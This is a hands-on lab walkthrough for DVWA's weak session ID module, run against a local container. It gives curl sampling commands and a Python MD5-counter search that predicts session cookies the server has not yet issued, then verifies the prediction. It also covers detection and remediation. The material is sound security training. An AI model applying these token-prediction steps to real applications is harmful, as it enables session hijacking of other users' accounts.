# Lab: DVWA Weak Session IDs

Collect session identifiers from DVWA's `weak_id` module at each security level, recover the generator behind them, and predict identifiers the server has not issued yet.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Session-Management · **Target:** DVWA v1.10 (`vulnerables/web-dvwa`) · **Difficulty:** Beginner · **Time:** ~45 min · **OWASP:** A02:2021

> [!info] Provenance — this lab was executed
> Every `Set-Cookie` header, cookie value and script output below was captured on the authoring host
> against `vulnerables/web-dvwa` bound to `127.0.0.1:8081`. The prediction in step 6 was verified by
> issuing three further requests and comparing them byte for byte against the predicted values.
> Timestamps and counter start values are specific to that run; yours will differ, and the
> *structure* — not the value — is what you are checking against.

> [!note] What this module does and does not do
> DVWA's `weak_id` module issues a cookie named `dvwaSession` purely to demonstrate the generator.
> **It does not gate access to anything** — DVWA's real session is the ordinary `PHPSESSID` produced
> by PHP. So this lab proves *predictability*, not *takeover*: you will predict identifiers the
> server has not yet issued, which is the finding. In an application where the same generator
> produced the authentication cookie, that prediction is account takeover, and the Impact section
> says so. Do not overstate the result in a report by claiming a hijack you did not perform.

## Objective

Take a session identifier you were issued, work out the algorithm that produced it, and use that
algorithm to write down the next three identifiers the server will hand out — then prove you were
right by asking for them. You will do this three times against three different generators: a bare
incrementing counter, a Unix timestamp, and an MD5 of a counter. The proof is three predicted
40-hex-digit-or-shorter strings, computed offline, that match the next three `Set-Cookie` headers
exactly.

## Prerequisites

Knowledge:

- What a session identifier is and why unpredictability is its only security property — see
  [[Session-Management]] and [[Session-Management-Vulnerabilities]].
- The measurement technique in [[Session-Token-Entropy-Testing]] and the attacker's side of it in
  [[Weak-Randomness-and-Token-Prediction]].
- Cookie attributes — `Secure`, `HttpOnly`, `Path`, `Domain`, `Max-Age` — from [[Cookie-Attributes]].
- How reading a `Set-Cookie` header differs from reading `document.cookie`, from [[Cookies]].

Tooling:

- Docker, `curl`, `python3` (`hashlib` only — no third-party packages).
- **Not required:** Burp Suite. Burp **Sequencer** is the standard professional tool for this test
  and applies a FIPS 140-2 style battery to a captured token sample; it is not installed on the
  authoring host, so this lab collects the sample with `curl` and reasons about it directly. That is
  slower and considerably more instructive, because Sequencer will happily tell you a token has low
  entropy without telling you what the generator *is* — and the generator is what you need in order
  to predict.

## Environment Setup

Check the port before binding. On the authoring host **port 8080 was already occupied**, so DVWA is
bound to **8081**:

```bash
ss -tlnp | grep -E ':(8080|8081)\b' || echo 'both free'
docker run -d --name dvwa -p 127.0.0.1:8081:80 vulnerables/web-dvwa
sleep 12
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8081/
```

```text
302
```

Browse to `http://127.0.0.1:8081/setup.php`, click **Create / Reset Database**, log in at
`/login.php` as `admin` / `password`, and set the level on `/security.php`. From the command line:

```bash
mkdir -p /tmp/awast-labs && cd /tmp/awast-labs && rm -f dvwa.jar

curl -s -c dvwa.jar http://127.0.0.1:8081/setup.php -o setup.html
T=$(grep -oP "name='user_token' value='\K[0-9a-f]{32}" setup.html)
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "create_db=Create / Reset Database&user_token=$T" http://127.0.0.1:8081/setup.php

LT=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/login.php \
     | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
  -d "username=admin&password=password&Login=Login&user_token=$LT" \
  http://127.0.0.1:8081/login.php

setlevel() {
  ST=$(curl -s -b dvwa.jar -c dvwa.jar http://127.0.0.1:8081/security.php \
       | grep -oP "name='user_token' value='\K[0-9a-f]{32}")
  curl -s -b dvwa.jar -c dvwa.jar -o /dev/null \
    -d "security=$1&seclev_submit=Submit&user_token=$ST" http://127.0.0.1:8081/security.php
  curl -s -b dvwa.jar http://127.0.0.1:8081/security.php \
    | grep -oP 'Security level is currently: <em>\K\w+'
}

setlevel low
```

```text
low
```

One detail that shapes the whole lab: the module issues a new `dvwaSession` **only on POST**. A
`GET` renders the page and sets nothing, so every sampling command below uses `-X POST`, and
`-D -` prints the response headers so you can read `Set-Cookie` directly instead of letting `curl`
swallow it into the jar.

## Walkthrough

### 1. Collect a sample at Low

Never analyse one token. Collect a run of them, in order, and look at the *sequence*:

```http
POST /vulnerabilities/weak_id/ HTTP/1.1
Host: 127.0.0.1:8081
Cookie: PHPSESSID=<your session>; security=low
Content-Length: 0
```

```bash
for i in 1 2 3 4 5; do
  curl -s -b dvwa.jar -D - -o /dev/null -X POST \
    http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -i '^set-cookie'
done
```

```text
Set-Cookie: dvwaSession=1
Set-Cookie: dvwaSession=2
Set-Cookie: dvwaSession=3
Set-Cookie: dvwaSession=4
Set-Cookie: dvwaSession=5
```

There is nothing to analyse. The identifier is a decimal counter, the next value is `6`, and every
identifier the application has ever issued is in the range `1..n`. Note also what is *missing* from
that header: no `Secure`, no `HttpOnly`, no `SameSite`, no `Path`, no expiry. The cookie is readable
by any script on the origin and is sent over plaintext HTTP.

The source confirms it:

```php
if ($_SERVER['REQUEST_METHOD'] == "POST") {
	if (!isset ($_SESSION['last_session_id'])) {
		$_SESSION['last_session_id'] = 0;
	}
	$_SESSION['last_session_id']++;
	$cookie_value = $_SESSION['last_session_id'];
	setcookie("dvwaSession", $cookie_value);
}
```

The counter lives in `$_SESSION`, so it is per-PHP-session here; a global counter would be worse
still, since it would let you enumerate every live user in the application by counting down from
your own value. Enumerating *backwards* is the attack — value `n-1` belongs to whoever logged in
just before you.

### 2. Medium — a timestamp

```bash
setlevel medium
for i in 1 2 3; do
  curl -s -b dvwa.jar -D - -o /dev/null -X POST \
    http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -i '^set-cookie'
  sleep 1
done
date -u +%s
```

```text
Set-Cookie: dvwaSession=1787239588
Set-Cookie: dvwaSession=1787239589
Set-Cookie: dvwaSession=1787239590
1787239598
```

Two observations, and the second is the one that matters. First, the values increase by exactly the
number of seconds you waited — the tell of a clock. Second, they are *within ten of the local
`date +%s`*, which identifies the encoding as a Unix epoch timestamp in seconds and pins the
generator's clock to yours. The source:

```php
if ($_SERVER['REQUEST_METHOD'] == "POST") {
	$cookie_value = time();
	setcookie("dvwaSession", $cookie_value);
}
```

Work out the real search space, because that number is what belongs in the report. To hijack a
session created in a known one-hour window you must try at most 3,600 values, and if you can narrow
the login time to a minute — from a "last seen" timestamp, an email receipt, a support ticket, a
webhook you triggered — it is 60. Against a token that is supposed to carry at least 64 bits of
entropy, this is an offline calculation, not a brute-force attack.

Time-derived identifiers also collide: two users who authenticate in the same second receive the
same identifier and, in a real application, the same session. See
[[Weak-Randomness-and-Token-Prediction]] for the family of clock-seeded generators this belongs to.

### 3. High — a hash that hides nothing

```bash
setlevel high
for i in 1 2 3; do
  curl -s -b dvwa.jar -D - -o /dev/null -X POST \
    http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -i '^set-cookie'
  sleep 1
done
```

```text
Set-Cookie: dvwaSession=c4ca4238a0b923820dcc509a6f75849b; expires=Thu, 20-Aug-2026 16:26:31 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081
Set-Cookie: dvwaSession=c81e728d9d4c2f636f067f89cc14862c; expires=Thu, 20-Aug-2026 16:26:32 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081
Set-Cookie: dvwaSession=eccbc87e4b5ce2fe28308fd9f2a7baf3; expires=Thu, 20-Aug-2026 16:26:34 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081
```

Now it *looks* random — 32 hexadecimal characters, no visible ordering, consecutive values sharing
no prefix. A tool that measures the sample as a bit stream will report high entropy, because MD5
output is uniformly distributed however predictable its input was. This is precisely where an
entropy score misleads you: **entropy of the output is not unpredictability of the input.**

Two of these values should look familiar to anyone who has spent time in a hash-cracking wordlist:
`c4ca4238a0b923820dcc509a6f75849b` is `md5("1")` and `c81e728d9d4c2f636f067f89cc14862c` is
`md5("2")`. Confirming the first guess costs nothing:

```bash
python3 -c "import hashlib; print(hashlib.md5(b'1').hexdigest())"
```

```text
c4ca4238a0b923820dcc509a6f75849b
```

```php
if ($_SERVER['REQUEST_METHOD'] == "POST") {
	if (!isset ($_SESSION['last_session_id_high'])) {
		$_SESSION['last_session_id_high'] = 0;
	}
	$_SESSION['last_session_id_high']++;
	$cookie_value = md5($_SESSION['last_session_id_high']);
	setcookie("dvwaSession", $cookie_value, time()+3600, "/vulnerabilities/weak_id/", $_SERVER['HTTP_HOST'], false, false);
}
```

It is the Low counter with a hash bolted on. Hashing a predictable value produces a predictable
value; the only thing the hash bought was the appearance of randomness, which is worse than nothing
because it defeats casual review.

While you are looking at that header, read the attributes too. The fifth argument to `setcookie()`
is the cookie's `Domain`, and DVWA passes `$_SERVER['HTTP_HOST']` — which here is `127.0.0.1:8081`,
**including the port**. RFC 6265 §4.1.1 defines the `Domain` attribute value as a domain name; it
has no port component, and cookies have no concept of a port at all. A malformed attribute like
this is not honoured, and the effective cookie ends up host-only. Check what your own browser
records in DevTools → Application → Cookies rather than trusting the header text. The sixth and
seventh arguments are `false` and `false`: no `Secure`, no `HttpOnly`.

### 4. Recover the counter offline

You do not need a rainbow table for a 32-bit-or-smaller keyspace; you need a loop. Capture one
cookie and search:

```bash
COOKIE=$(curl -s -b dvwa.jar -D - -o /dev/null -X POST \
  http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -oP 'dvwaSession=\K[0-9a-f]+')
echo "captured: $COOKIE"
```

```text
captured: a87ff679a2f3e71d9181a67b7542122c
```

```python
import hashlib
import sys

target = sys.argv[1]

for n in range(1, 100_001):
    if hashlib.md5(str(n).encode()).hexdigest() == target:
        print(f"recovered counter = {n}")
        print("next 3 predicted cookies:")
        for k in (n + 1, n + 2, n + 3):
            print(f"  {k} -> {hashlib.md5(str(k).encode()).hexdigest()}")
        break
else:
    print("not found in 1..100000")
```

```bash
python3 predict.py "$COOKIE"
```

```text
recovered counter = 4
next 3 predicted cookies:
  5 -> e4da3b7fbbce2345d7772b0674a318d5
  6 -> 1679091c5a880faf6fb5e6087eb1b2dc
  7 -> 8f14e45fceea167a5a36dedd4bea2543
```

One hundred thousand MD5 computations is a few hundredths of a second. A generator whose entire
state space fits in a `for` loop has no security value regardless of what it is hashed with.

### 5. Verify the prediction

This is the step that turns a hypothesis into a finding. Ask the server for the next three
identifiers and compare:

```bash
for i in 1 2 3; do
  curl -s -b dvwa.jar -D - -o /dev/null -X POST \
    http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -oP 'dvwaSession=\K[0-9a-f]+'
done
```

```text
e4da3b7fbbce2345d7772b0674a318d5
1679091c5a880faf6fb5e6087eb1b2dc
8f14e45fceea167a5a36dedd4bea2543
```

Three for three, byte for byte, against values computed before the requests were sent. In an
application where `dvwaSession` were the authentication cookie, you would now hold the session
identifiers of the next three users to sign in — and, counting downward, of everyone who signed in
before you. That is the sentence to put in the report, and it is why this class is rated as high
severity even though nothing "crashed".

### 6. Impossible — and why "better" is still not "correct"

```bash
setlevel impossible
for i in 1 2 3; do
  curl -s -b dvwa.jar -D - -o /dev/null -X POST \
    http://127.0.0.1:8081/vulnerabilities/weak_id/ | grep -i '^set-cookie'
  sleep 1
done
```

```text
Set-Cookie: dvwaSession=68b135d328851ad909b65a2ba44e7a5f60d8e739; expires=Thu, 20-Aug-2026 16:26:35 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081; secure; HttpOnly
Set-Cookie: dvwaSession=e9c731dddd869fb56737aeb13d791a870d6e1190; expires=Thu, 20-Aug-2026 16:26:36 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081; secure; HttpOnly
Set-Cookie: dvwaSession=e79f82e7c9579079510506e6d88b1982134b75fc; expires=Thu, 20-Aug-2026 16:26:37 GMT; Max-Age=3600; path=/vulnerabilities/weak_id/; domain=127.0.0.1:8081; secure; HttpOnly
```

```php
if ($_SERVER['REQUEST_METHOD'] == "POST") {
	$cookie_value = sha1(mt_rand() . time() . "Impossible");
	setcookie("dvwaSession", $cookie_value, time()+3600, "/vulnerabilities/weak_id/", $_SERVER['HTTP_HOST'], true, true);
}
```

The cookie attributes are now right: `Secure` and `HttpOnly` are both set, the `Path` is scoped to
the feature, and there is a one-hour expiry. Those are real improvements and worth acknowledging.

The *generator*, though, is still not correct, and this is the nuance the level name obscures.
`mt_rand()` is the Mersenne Twister — a fast, statistically excellent, **non-cryptographic** PRNG.
Its output is fully determined by its internal state, that state is recoverable from a sufficient
run of observed outputs, and it is not a supported source of security-relevant randomness. The
PHP manual says so directly on the `random_bytes()` page, which is the function that should have
been used here. The `. time()` and `. "Impossible"` additions contribute a value you already know
and a constant, so neither adds unpredictability.

Practically: predicting these values is far harder than steps 3–5 and requires many raw `mt_rand()`
outputs, which this endpoint does not give you — it gives you SHA-1 of them. So report the
attributes as fixed and the generator as still non-compliant, and do not claim an exploit you
cannot demonstrate. [[Weak-Randomness-and-Token-Prediction]] covers what recovering Mersenne
Twister state actually requires.

### 7. Generalise: what to do when the source is not in front of you

DVWA prints its own source. Real targets do not, so the ordering discipline matters:

1. **Collect a sequence, not a sample** — 20 to 50 tokens, in order, ideally from a clean session,
   and record the wall-clock time of each. Half the generators in the wild are clocks.
2. **Decode before you measure.** Base64, hex, URL-encoding and JWT segments are all common
   wrappers. A token that scores well as opaque bytes may be a base64 blob containing
   `user=42|role=user|ts=1787239588` — see [[Session-Puzzling]] for what that structure enables.
3. **Look for structure**: constant prefixes or suffixes, fixed length, a field that changes only
   at midnight, a monotonic component, values that differ only in their low bytes.
4. **Diff two tokens** issued a known interval apart. If the difference equals the interval, you
   have a clock.
5. **Try the cheap hashes.** MD5 and SHA-1 of small integers, of the username, of the email, of the
   timestamp. This is a dozen lines of Python and it succeeds more often than it should.
6. **Only then measure entropy**, and treat the result as a lower bound on how bad things are —
   never as evidence that the token is safe. Step 3 is the counter-example.
7. **Check the transport and the attributes too**, since a perfectly random token still fails if it
   is sent over HTTP or readable from JavaScript. [[Session-Token-Entropy-Testing]] and
   [[Cookie-Attributes]] cover both halves.

## Expected Result

> [!success] Proof of exploitation
> At **Low**, five consecutive POSTs return `dvwaSession=1` through `dvwaSession=5`. At **High**, a
> captured cookie of `a87ff679a2f3e71d9181a67b7542122c` is resolved offline to the counter value
> `4`, and the three values computed from it — `e4da3b7fbbce2345d7772b0674a318d5`,
> `1679091c5a880faf6fb5e6087eb1b2dc` and `8f14e45fceea167a5a36dedd4bea2543` — are then returned by
> the server, in that order, as the next three `Set-Cookie` headers. Prediction precedes issuance;
> that ordering is the finding.

## Detection

| Source | Signal |
| --- | --- |
| Web server access log | Weak on its own. The sampling requests are ordinary POSTs to a legitimate endpoint: `172.17.0.1 - - [20/Aug/2026:15:30:44 +0000] "POST /vulnerabilities/weak_id/ HTTP/1.1" 200 3952 "-" "curl/8.20.0"`. Three of those in one second from one client is the only anomaly, and only volume distinguishes it from a user with a fast finger. The identifiers themselves are in the *response* headers and are never logged. |
| Session store / application audit log | The right place. Many sessions created from one IP in a short window, sessions created without a preceding successful authentication, or a session whose identifier was never issued by the server but is presented anyway — the last of these is definitive and requires the server to check presented identifiers against its own store. |
| Authentication events | The attack that follows prediction shows up as a session being used from a second IP, user agent or ASN while the legitimate one is still active. Binding a session to a client fingerprint makes this a detection, not just a curiosity — see [[Concurrent-Session-Handling]]. |
| Sequential-identifier probing | Where identifiers are guessable, the attacker's failed guesses are visible as a run of requests presenting identifiers that are close to a valid one but do not exist. Log unknown-session-identifier events; almost nobody does, and it is the cheapest high-fidelity signal available for this class. |
| Response headers at a proxy | A `Set-Cookie` whose value is short, decimal, or equal to the current epoch is detectable by pattern from outside the application. This belongs in a pre-production check, not in a SOC alert. |

What a defender would **not** see: steps 4 and 5 are the exploitation, and step 4 happens
**entirely offline**. There is no request to detect between capturing one cookie and knowing the
next three. This is the defining property of predictable-token findings — the compromise leaves no
trace before it succeeds — and it is why the control has to be prevention rather than monitoring.

## Remediation

```php
<?php
// Corrected implementation.
//
// 1. Use the CSPRNG. random_bytes() is the only correct source in PHP for a
//    security-relevant value; it draws from the OS entropy pool and throws on
//    failure rather than silently returning something weaker.
$cookie_value = bin2hex(random_bytes(32));   // 256 bits, 64 hex characters

// 2. Set every attribute the identifier needs to survive the network and the DOM.
setcookie('sessionId', $cookie_value, [
    'expires'  => time() + 1800,   // absolute cap, enforced server-side as well
    'path'     => '/',
    'domain'   => '',              // host-only; never widen to a parent domain
    'secure'   => true,            // HTTPS only
    'httponly' => true,            // unreadable from document.cookie
    'samesite' => 'Lax',           // 'Strict' where the UX allows it
]);
```

Better still, in PHP: do not roll a session identifier at all. Use the built-in session handler with
`session.use_strict_mode=1` (so the server refuses an identifier it did not issue),
`session.cookie_secure=1`, `session.cookie_httponly=1`, `session.cookie_samesite=Lax`, and call
`session_regenerate_id(true)` on every privilege change.

Defence in depth, in priority order:

1. **Generate identifiers with a CSPRNG** — `random_bytes()` in PHP, `secrets.token_urlsafe()` in
   Python, `crypto.randomBytes()` in Node, `SecureRandom` in Java. Never `rand()`, `mt_rand()`,
   `uniqid()`, `time()`, a counter, or a hash of any of them. This removes the vulnerability class;
   everything below only limits the damage.
2. **At least 128 bits of entropy** in the identifier, per the OWASP Session Management Cheat Sheet.
   64 hex characters is 256 bits and costs nothing.
3. **Reject identifiers the server did not issue.** Strict mode turns a successful guess into a
   logged failure instead of a session — and closes [[Session-Fixation]] at the same time.
4. **Regenerate the identifier on authentication and on any privilege change**, and invalidate the
   old one server-side rather than only clearing the cookie.
5. **Set `Secure`, `HttpOnly` and `SameSite`,** scope `Path` and `Domain` as narrowly as the
   application allows, and enforce both an idle and an absolute timeout **on the server** — see
   [[Logout-and-Session-Timeout-Testing]].
6. **Do not put meaning in the identifier.** A token that encodes a user ID or a role invites
   [[Session-Puzzling]]; keep the identifier opaque and hold the state server-side.

The tempting-but-wrong fix is exactly the one DVWA labels **High**: hash the existing value. Hashing
changes how the output looks and not how hard it is to guess. If the input to the hash is a counter,
a timestamp or a username, the output is a counter, a timestamp or a username.

## Cleanup

```bash
docker rm -f dvwa
rm -f /tmp/awast-labs/dvwa.jar /tmp/awast-labs/setup.html /tmp/awast-labs/predict.py
```

Clear the `dvwaSession` cookie from any browser you used — it is set with a one-hour `Max-Age` and
scoped to `/vulnerabilities/weak_id/`, so it will otherwise linger and confuse the next lab.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| No `Set-Cookie` in the response | The request was a GET | The module only issues a cookie on POST — use `curl -X POST` |
| `Set-Cookie` is `PHPSESSID`, not `dvwaSession` | You are looking at the login or security page, not the module | Target `/vulnerabilities/weak_id/` specifically |
| Redirected to `/login.php` | Session cookie missing or expired | Re-run the authentication block and reuse `dvwa.jar` |
| The counter does not start at 1 | `$_SESSION['last_session_id']` persists for the life of your PHP session | Expected — recover the current value with the script in step 4 rather than assuming a start point |
| `predict.py` prints `not found in 1..100000` | The level is not High, or the cookie is not an MD5 of a small integer | Confirm the level took effect, and check the value's length: 32 hex at High, 40 hex at Impossible |
| Values look random at Low | The security cookie did not change | Re-run `setlevel low` and confirm it echoes `low` |
| Prediction in step 5 does not match | Another request consumed a counter value between capture and verification | Use a fresh session, and do not browse the module in a browser while the script runs |

## References

- [DVWA — digininja/DVWA](https://github.com/digininja/DVWA) — upstream project; the per-level source quoted above is printed by the application's own **View Source** button.
- [PHP Manual — `random_bytes`](https://www.php.net/manual/en/function.random-bytes.php) — the CSPRNG the Remediation section uses.
- [PHP Manual — `mt_rand`](https://www.php.net/manual/en/function.mt-rand.php) — documents Mersenne Twister as unsuitable for cryptographic purposes.
- [PHP Manual — Session runtime configuration](https://www.php.net/manual/en/session.configuration.php) — `session.use_strict_mode`, `session.cookie_secure`, `session.cookie_httponly`, `session.cookie_samesite`.
- [OWASP Cheat Sheet Series — Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) — the 128-bit entropy floor and the regeneration rules.
- [OWASP Web Security Testing Guide — Testing for Weak Session Token Generation](https://owasp.org/www-project-web-security-testing-guide/) — the methodology behind steps 1 to 7.
- [RFC 6265 — HTTP State Management Mechanism (IETF)](https://www.rfc-editor.org/rfc/rfc6265) — §4.1.1 defines the `Set-Cookie` grammar, including the `Domain` attribute that DVWA malforms at High.
- [CWE-330: Use of Insufficiently Random Values](https://cwe.mitre.org/data/definitions/330.html) — MITRE maps this weakness to OWASP Top Ten 2021 category A02:2021 Cryptographic Failures.
- [CWE-6: J2EE Misconfiguration — Insufficient Session-ID Length](https://cwe.mitre.org/data/definitions/6.html) and [CWE-384: Session Fixation](https://cwe.mitre.org/data/definitions/384.html) — the neighbouring weaknesses in this family.

## Related

- [[Session-Token-Entropy-Testing]] — the measurement methodology this lab exercises, and why an entropy score alone would have passed the High level.
- [[Weak-Randomness-and-Token-Prediction]] — the attacker's catalogue of predictable generators, including Mersenne Twister state recovery.
- [[Session-Management-Vulnerabilities]] — where token prediction sits among the other session failures.
- [[Session-Management]] — how server-side session state is meant to work.
- [[Cookie-Attributes]] — `Secure`, `HttpOnly`, `SameSite`, `Path` and `Domain`, all visible in the step 3 and step 6 headers.
- [[Cookies]] — the header mechanics behind every capture in this lab.
- [[Session-Fixation]] — the attack that strict mode closes alongside prediction.
- [[Session-Puzzling]] — what happens when the identifier carries meaning instead of being opaque.
- [[Concurrent-Session-Handling]] — the control that makes a predicted-session takeover detectable.
- [[Logout-and-Session-Timeout-Testing]] — the server-side lifetime limits that bound the damage.
- [[Types-of-Session-Hijacking]] — prediction in context with theft, fixation and sidejacking.
- [[Lab-JWT-Algorithm-Confusion]] — the same lesson in a token format that carries its own signature.
- DVWA-Lab-Setup — build instructions for the target used here.
